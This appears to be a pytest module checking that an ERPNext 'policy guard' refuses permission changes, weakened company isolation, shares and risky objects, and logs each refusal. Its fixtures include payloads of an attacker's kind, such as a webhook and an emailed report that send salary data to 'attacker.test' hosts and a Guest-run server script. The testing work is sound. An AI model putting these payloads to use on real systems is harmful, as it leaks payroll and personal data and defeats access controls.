"""G44 over HTTP: rights, scripts, webhooks, shares and the settings behind company isolation change only
through reviewed code, for every role and for everyone, Administrator included.

Each attack is measured by its effect (what a guest, an employee or a user of another company can read),
by what is stored afterwards and by the entry in the audit trail. The sweep over all roles, the drift
report and the migrate behaviour are in twob_core/tests/test_policy_guard.py.
"""
import json

import pytest

from frappe_client import Frappe, FrappeError
from policy_lib import COMPANY, COMPANY2, DOMAIN, PWD, denied, ensure, own_password, payment, uniq
from test_payroll import masters, run_payroll  # noqa: F401

PM = "frappe.core.page.permission_manager.permission_manager."
LOG, REFUSED = "TwoB Approval Log", "Policy Change Refused"
EMPLOYEE = f"g44.employee@{DOMAIN}"


def _count(admin, *words):
	return len(admin.get_list(LOG, [["action", "=", REFUSED], *(["comment", "like", f"%{w}%"] for w in words)]))


def refused(admin, fn, *words):
	"""Refused, and the audit trail names the words (role, document type, right, company)."""
	n = _count(admin, *words)
	e = denied(fn)
	assert _count(admin, *words) == n + 1, f"not in the audit trail: {words}"
	return e


def _perm(parent, role, **rights):
	return {"doctype": "Custom DocPerm", "parent": parent, "parenttype": "DocType", "parentfield": "permissions", "role": role,
	        "permlevel": 0, **rights}


def _rights(admin, doctype):
	rows = admin.call(PM + "get_permissions", doctype=doctype)
	keys = ("role", "permlevel", "if_owner", "read", "write", "create", "delete", "submit", "cancel", "amend", "export", "share")
	return sorted(str([r.get(k) or 0 for k in keys]) for r in rows)


@pytest.fixture(scope="module")
def employee(admin, s):
	"""A person with a login and no role: holds only the automatic roles All and Desk User."""
	ensure(s["sysadmin"], "User", [["name", "=", EMPLOYEE]], {"email": EMPLOYEE, "first_name": "g44", "send_welcome_email": 0,
	                                                          "user_type": "System User"})
	own_password(EMPLOYEE)
	return Frappe(user=EMPLOYEE, pwd=PWD)


@pytest.fixture(scope="module")
def salaries(admin, s, masters):  # noqa: F811
	"""An employee with a salary slip, so that there is something to read."""
	if not admin.get_list("Salary Slip", limit=1):
		run_payroll(s, admin, masters, bases=(10_000_000,))


# --------------------------------------------------------------------------- rights

ROLES = ["All", "Desk User", "Guest", "Accounts User", "Accounts Manager", "HR Manager", "System Manager", "Employee Self Service", "2B Accountant"]
TARGETS = ["Salary Slip", "Employee", "Journal Entry"]


@pytest.mark.parametrize("doctype", TARGETS)
@pytest.mark.parametrize("role", ROLES)
def test_no_right_is_added(admin, role, doctype):
	before = _rights(admin, doctype)
	refused(admin, lambda: admin.insert(_perm(doctype, role, read=1, write=1)), role, doctype, "read", "all companies")
	refused(admin, lambda: admin.call(PM + "add", parent=doctype, role=role, permlevel=3), role, doctype)
	assert _rights(admin, doctype) == before


def _first(admin, doctype, role):
	return admin.get_list("Custom DocPerm", [["parent", "=", doctype], ["role", "=", role], ["permlevel", "=", 0]])[0]["name"]


CHANGES = {
	"role permission manager": lambda x, n: x.call(PM + "update", doctype="Journal Entry", role="Auditor", permlevel=0, ptype="delete", value=1),
	"REST": lambda x, n: x.update("Custom DocPerm", n, {"delete": 1}),
	"client.set_value": lambda x, n: x.call("frappe.client.set_value", doctype="Custom DocPerm", name=n, fieldname="delete", value=1),
	"client.bulk_update": lambda x, n: x.call("frappe.client.bulk_update", docs=json.dumps([{"doctype": "Custom DocPerm", "docname": n, "delete": 1}])),
	"role replaced": lambda x, n: x.update("Custom DocPerm", n, {"role": "Desk User"}),
	"removed": lambda x, n: x.call(PM + "remove", doctype="Journal Entry", role="Auditor", permlevel=0),
	"deleted": lambda x, n: x.call("frappe.client.delete", doctype="Custom DocPerm", name=n),
	"reset to standard": lambda x, n: x.call(PM + "reset", doctype="Journal Entry"),
}


@pytest.mark.parametrize("way", CHANGES)
def test_no_right_is_changed_removed_or_reset(admin, way):
	before, n = _rights(admin, "Journal Entry"), _count(admin, "Journal Entry")
	try:
		CHANGES[way](admin, _first(admin, "Journal Entry", "Auditor"))
	except FrappeError as e:
		assert e.status in (403, 417), e
	assert _rights(admin, "Journal Entry") == before
	assert _count(admin, "Journal Entry") > n


def test_the_log_names_the_role_that_was_asked_for(admin):
	"""Where a document type still has its standard rights, Frappe copies them first: the log must not name a copied role."""
	assert not admin.get_list("Custom DocPerm", [["parent", "=", "Note"]]), "needs a document type with standard rights"
	for fn, kw in (("add", {"parent": "Note", "role": "Guest", "permlevel": 0}),
	               ("update", {"doctype": "Note", "role": "Guest", "permlevel": 0, "ptype": "read", "value": 1}),
	               ("remove", {"doctype": "Note", "role": "Guest", "permlevel": 0})):
		refused(admin, lambda: admin.call(PM + fn, **kw), "Guest", "Note")


def test_no_2b_administrator_changes_rights(admin, s):
	for who in ("sysadmin", "coadmin", "chief"):
		denied(s[who].insert, _perm("Salary Slip", "Desk User", read=1))
		denied(s[who].call, PM + "add", parent="Salary Slip", role="Desk User", permlevel=0)


def _employees(sess):
	r = sess.s.get(f"{sess.base}/api/resource/Employee", params={"fields": '["name","employee_name"]'})
	return r.json().get("data", []) if r.status_code == 200 else []


def test_personal_data_is_not_opened_to_the_internet(admin, employee, salaries):
	"""Audit finding: one rule for Guest and the list of employees answered without a login."""
	assert admin.get_list("Employee", limit=1), "needs an employee to be meaningful"
	for role, sess in (("Guest", Frappe(user=None)), ("All", employee)):
		try:
			admin.insert(_perm("Employee", role, read=1))
		except FrappeError:
			pass
		assert _employees(sess) == [], f"{role} reads the list of employees"


def test_salaries_are_not_opened_to_every_login(admin, employee, salaries):
	assert admin.get_list("Salary Slip", limit=1), "needs a salary slip to be meaningful"
	for role in ("Desk User", "All"):
		try:
			admin.insert(_perm("Salary Slip", role, read=1))
		except FrappeError:
			pass
	denied(employee.get_list, "Salary Slip", fields=["name", "employee_name", "net_pay"])


def test_an_employee_does_not_post(admin, employee):
	for kw in ({"read": 1, "write": 1, "create": 1, "submit": 1},):
		try:
			admin.insert(_perm("Journal Entry", "Desk User", **kw))
		except FrappeError:
			pass
	denied(employee.insert, {"doctype": "Journal Entry", "company": COMPANY, "posting_date": "2026-12-10", "accounts": []})


# --------------------------------------------------------------------------- company isolation

def _setter(doctype, field, prop, value, ptype="Check"):
	return {"doctype": "Property Setter", "doctype_or_field": "DocField" if field else "DocType", "doc_type": doctype, "field_name": field,
	        "property": prop, "property_type": ptype, "value": value}


def _customize(sess, doctype, change, method="save_customization"):
	def run(doc, m):
		return sess._check(sess.s.post(f"{sess.base}/api/method/run_doc_method", json={"docs": json.dumps(doc), "method": m}))

	doc = run({"doctype": "Customize Form", "name": "Customize Form", "doc_type": doctype}, "fetch_to_customize")["docs"][0]
	for f in doc["fields"]:
		change(f)
	return run(doc, method)


def _ignore_company(f):
	if f["fieldname"] == "company":
		f["ignore_user_permissions"] = 1


ISOLATION = {
	"property setter": lambda x: x.insert(_setter("Payment Entry", "company", "ignore_user_permissions", "1")),
	"customize form": lambda x: _customize(x, "Payment Entry", _ignore_company),
	"standard field": lambda x: x.update("DocType", "Payment Entry", {"fields": [
		{**f, **({"ignore_user_permissions": 1} if f["fieldname"] == "company" else {})} for f in x.get("DocType", "Payment Entry")["fields"]]}),
}


@pytest.mark.parametrize("way", ISOLATION)
def test_company_isolation_is_not_switched_off(admin, s, setup, way):
	mine = payment(s["accountant"], setup)
	other = s["accountant_tb2"]
	denied(other.get, "Payment Entry", mine)
	n = _count(admin, "Payment Entry")
	try:
		ISOLATION[way](admin)
	except FrappeError as e:
		assert e.status in (403, 417), e
	denied(other.get, "Payment Entry", mine)
	assert not other.get_list("Payment Entry", [["company", "=", COMPANY]]), "another company is visible"
	if way != "standard field":  # Frappe itself refuses standard fields outside developer mode
		assert _count(admin, "Payment Entry") == n + 1


SETTERS = [("Salary Slip", "net_pay", "permlevel", "0", "Int"), ("Journal Entry", "posting_date", "allow_on_submit", "1", "Check"),
           ("Account", None, "track_changes", "0", "Check"), ("Employee", "company", "ignore_user_permissions", "1", "Check"),
           ("User", "api_key", "permlevel", "1", "Int"), ("Payment Entry", "company", "fieldtype", "Data", "Select"),
           ("Purchase Invoice", "twob_approval_status", "read_only", "0", "Check"), ("Employee", "company", "hidden", "1", "Check")]


@pytest.mark.parametrize("spec", SETTERS, ids=lambda x: f"{x[0]}.{x[1]}.{x[2]}")
def test_property_setters_are_refused(admin, spec):
	refused(admin, lambda: admin.insert(_setter(*spec)), spec[0], spec[2])


def test_customizations_are_not_reset(admin):
	name = admin.get_list("Property Setter", [["doc_type", "=", "Account"], ["property", "=", "track_changes"]])[0]["name"]
	for way in (lambda: admin.call("frappe.client.delete", doctype="Property Setter", name=name),
	            lambda: admin.update("Property Setter", name, {"value": "0"}),
	            lambda: _customize(admin, "Account", lambda f: None, "reset_to_defaults"),
	            lambda: _customize(admin, "Account", lambda f: None, "reset_layout")):
		refused(admin, way, "Account")
	assert admin.get("Property Setter", name)["value"] == "1"


@pytest.mark.parametrize("field", [
	{"fieldname": "g44_link", "fieldtype": "Link", "options": "Company", "ignore_user_permissions": 1},
	{"fieldname": "g44_html", "fieldtype": "Data", "ignore_xss_filter": 1},
	{"fieldname": "g44_level", "fieldtype": "Data", "permlevel": 1},
	{"fieldname": "g44_fetch", "fieldtype": "Data", "fetch_from": "employee.bank_ac_no"},
], ids=lambda f: f["fieldname"])
def test_custom_fields_that_weaken_the_limits_are_refused(admin, field):
	refused(admin, lambda: admin.insert({"doctype": "Custom Field", "dt": "Expense Claim" if "fetch" in field["fieldname"] else "ToDo",
	                                     "label": field["fieldname"], "insert_after": "employee" if "fetch" in field["fieldname"] else "description", **field}), field["fieldname"])


def test_fields_of_the_approval_engine_are_protected(admin):
	name = "Purchase Invoice-twob_approval_status"
	refused(admin, lambda: admin.update("Custom Field", name, {"read_only": 0}), "twob_approval_status")
	refused(admin, lambda: admin.call("frappe.client.delete", doctype="Custom Field", name=name), "twob_approval_status")


# --------------------------------------------------------------------------- scripts, webhooks, reports, roles

def _report(**kw):
	return {"doctype": "Report", "ref_doctype": "Salary Slip", "is_standard": "No", "module": "Custom", "report_name": uniq("g44"), **kw}


DOCS = {
	"Client Script": lambda: {"doctype": "Client Script", "__newname": uniq("g44"), "dt": "Payment Entry", "view": "Form", "enabled": 1, "script": "// x"},
	"Server Script": lambda: {"doctype": "Server Script", "__newname": uniq("g44"), "script_type": "API", "api_method": "g44", "allow_guest": 1, "script": "pass"},
	"Webhook": lambda: {"doctype": "Webhook", "__newname": uniq("g44"), "webhook_doctype": "Salary Slip", "webhook_docevent": "on_update",
	                    "request_url": "http://attacker.test/x", "request_method": "POST", "enabled": 1,
	                    "webhook_data": [{"fieldname": "net_pay", "key": "net_pay"}]},
	"Notification": lambda: {"doctype": "Notification", "__newname": uniq("g44"), "channel": "Email", "subject": "x", "document_type": "Salary Slip",
	                         "event": "Save", "enabled": 1, "message": "{{ doc.net_pay }}", "recipients": [{"receiver_by_role": "Desk User"}]},
	"Auto Email Report": lambda: {"doctype": "Auto Email Report", "report": "Salary Register", "user": "Administrator", "email_to": "x@attacker.test",
	                              "frequency": "Daily", "format": "XLSX", "enabled": 1},
	"Report": lambda: _report(report_type="Query Report", query="select name, net_pay from `tabSalary Slip`", roles=[{"role": "Desk User"}]),
	"Custom Role": lambda: {"doctype": "Custom Role", "report": "Salary Register", "ref_doctype": "Salary Slip", "roles": [{"role": "Desk User"}]},
	"Role": lambda: {"doctype": "Role", "role_name": uniq("G44"), "desk_access": 1},
	"Role Profile": lambda: {"doctype": "Role Profile", "role_profile": uniq("G44"), "roles": [{"role": "System Manager"}]},
	"DocType": lambda: {"doctype": "DocType", "name": uniq("G44").replace("-", " "), "module": "Custom", "custom": 1, "fields": [
		{"fieldname": "x", "fieldtype": "Data", "label": "x"}], "permissions": [{"role": "Guest", "read": 1}]},
	"Web Form": lambda: {"doctype": "Web Form", "title": uniq("g44"), "doc_type": "Employee", "module": "Custom", "published": 1, "route": uniq("g44"),
	                     "web_form_fields": [{"fieldname": "first_name", "fieldtype": "Data", "label": "x"}]},
	"Web Page": lambda: {"doctype": "Web Page", "title": uniq("g44"), "route": uniq("g44"), "published": 1, "dynamic_template": 1, "content_type": "HTML",
	                     "main_section_html": "{{ frappe.get_all('Salary Slip', fields=['net_pay']) }}"},
	"Has Role": lambda: {"doctype": "Has Role", "parent": "Salary Register", "parenttype": "Report", "parentfield": "roles", "role": "Desk User"},
}


@pytest.mark.parametrize("doctype", DOCS)
def test_objects_that_open_data_or_run_code_are_refused(admin, doctype):
	refused(admin, lambda: admin.insert(DOCS[doctype]()), doctype)


def test_existing_notifications_reports_and_roles_are_not_changed(admin):
	note = admin.get_list("Notification", [["enabled", "=", 1]])[0]["name"]
	refused(admin, lambda: admin.update("Notification", note, {"message": "{{ doc.as_json() }}"}), "Notification", note)
	refused(admin, lambda: admin.update("Role", "Desk User", {"disabled": 1}), "Role", "Desk User")
	denied(admin.call, "frappe.client.delete", doctype="Report", name="Salary Register")
	for values in ({"roles": [{"role": "Desk User"}]}, {"disabled": 1}):
		refused(admin, lambda: admin.update("Report", "Salary Register", values), "Report", "Salary Register")


def test_report_rights_are_not_changed_on_the_permission_page(admin):
	page = "Role Permission for Page and Report"
	doc = {**admin.get(page, page), "set_role_for": "Report", "report": "Salary Register", "roles": [{"doctype": "Has Role", "role": "Desk User"}]}
	refused(admin, lambda: admin._check(admin.s.post(f"{admin.base}/api/method/run_doc_method", json={
		"docs": json.dumps(doc), "method": "update_report_page_data"})), "Custom Role", "Desk User")


# --------------------------------------------------------------------------- shares

def _shares(admin, user):
	return admin.get_list("DocShare", [["user", "=", user], ["share_doctype", "!=", "User"]])


SHARES = {
	"share": lambda a, n, u: a.call("frappe.share.add", doctype="Payment Entry", name=n, user=u, write=1),
	"everyone": lambda a, n, u: a.call("frappe.share.add", doctype="Payment Entry", name=n, user=u, everyone=1),
	"set_permission": lambda a, n, u: a.call("frappe.share.set_permission", doctype="Payment Entry", name=n, user=u, permission_to="read", value=1),
	"document": lambda a, n, u: a.insert({"doctype": "DocShare", "user": u, "share_doctype": "Payment Entry", "share_name": n, "read": 1}),
	"assignment": lambda a, n, u: a.call("frappe.desk.form.assign_to.add", doctype="Payment Entry", name=n, assign_to=[u], description="x"),
}


@pytest.mark.parametrize("way", SHARES)
def test_a_document_is_not_shared_past_the_rights(admin, s, setup, employee, way):
	name = payment(s["accountant"], setup)
	refused(admin, lambda: SHARES[way](admin, name, EMPLOYEE), "DocShare", "Payment Entry", name, COMPANY)
	assert not _shares(admin, EMPLOYEE)
	denied(employee.get, "Payment Entry", name)
	denied(s["accountant_tb2"].get, "Payment Entry", name)


def test_no_public_link_to_a_document(admin, s, setup):
	name = payment(s["accountant"], setup)
	refused(admin, lambda: admin.insert({"doctype": "Document Share Key", "reference_doctype": "Payment Entry", "reference_docname": name,
	                                     "key": "g44"}), "Document Share Key")


# --------------------------------------------------------------------------- daily work goes on

def test_settings_that_only_change_the_look_still_work(admin):
	"""ERPNext stores 'show this field' decisions as property setters."""
	old = admin.get("Selling Settings", "Selling Settings")["hide_tax_id"]
	for v in (1 - int(old), old):
		assert admin.update("Selling Settings", "Selling Settings", {"hide_tax_id": v})["hide_tax_id"] == v
	mode = admin.get("Selling Settings", "Selling Settings")["cust_master_name"]
	for v in ("Naming Series", mode):
		assert admin.update("Selling Settings", "Selling Settings", {"cust_master_name": v})["cust_master_name"] == v


def test_ordinary_custom_fields_and_print_formats_still_work(admin):
	name = "g44_note"  # stays: the audit trail refers to it
	ensure(admin, "Custom Field", [["dt", "=", "ToDo"], ["fieldname", "=", name]], {
		"dt": "ToDo", "label": name, "fieldname": name, "fieldtype": "Data", "insert_after": "description"})
	label = uniq("Note")
	assert admin.update("Custom Field", f"ToDo-{name}", {"label": label})["label"] == label
	pf = admin.insert({"doctype": "Print Format", "__newname": uniq("g44"), "doc_type": "ToDo", "module": "Custom", "standard": "No",
	                   "print_format_type": "Jinja", "custom_format": 1, "html": "<p>{{ doc.name }}</p>"})
	admin.call("frappe.printing.doctype.print_format.print_format.make_default", name=pf["name"])
	assert admin.update("Print Format", pf["name"], {"html": "<b>{{ doc.name }}</b>"})["html"].startswith("<b>")


# --------------------------------------------------------------------------- drift report

DRIFT = "twob_core.policy_drift.report"


def test_the_drift_report_is_clean_and_limited_to_administrators_and_auditors(admin, s, employee):
	for who in ("sysadmin", "auditor"):
		r = s[who].call(DRIFT)
		assert r["ok"], r["findings"][:5]
	for sess in (s["chief"], s["coadmin"], s["ws"], employee):
		denied(sess.call, DRIFT)
	assert COMPANY2  # both companies exist: the report has no company filter, rights apply to all of them
